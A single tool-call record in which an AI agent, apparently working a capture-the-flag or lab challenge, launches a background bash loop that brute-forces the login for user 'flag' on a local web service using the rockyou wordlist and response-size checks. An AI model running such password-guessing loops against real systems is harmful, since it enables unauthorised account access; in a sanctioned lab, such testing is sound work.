# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"nohup bash -c 'for p in $(head -20000 /tmp/rockyou.txt); do r=$(curl -s -o /dev/null -w \"%{size_download}\" -X POST -d \"username=flag\u0026user_id=10001\u0026password=$p\" http://127.0.0.1:32842/password/flag); if [ \"$r\" != \"1291\" ]; then echo \"HIT:$p:$r\"; break; fi; done' \u003e /tmp/pw_brute.log 2\u003e\u00261 \u0026 echo started_$!","timeout":10},"identifier":"brute_flag_password"}
```

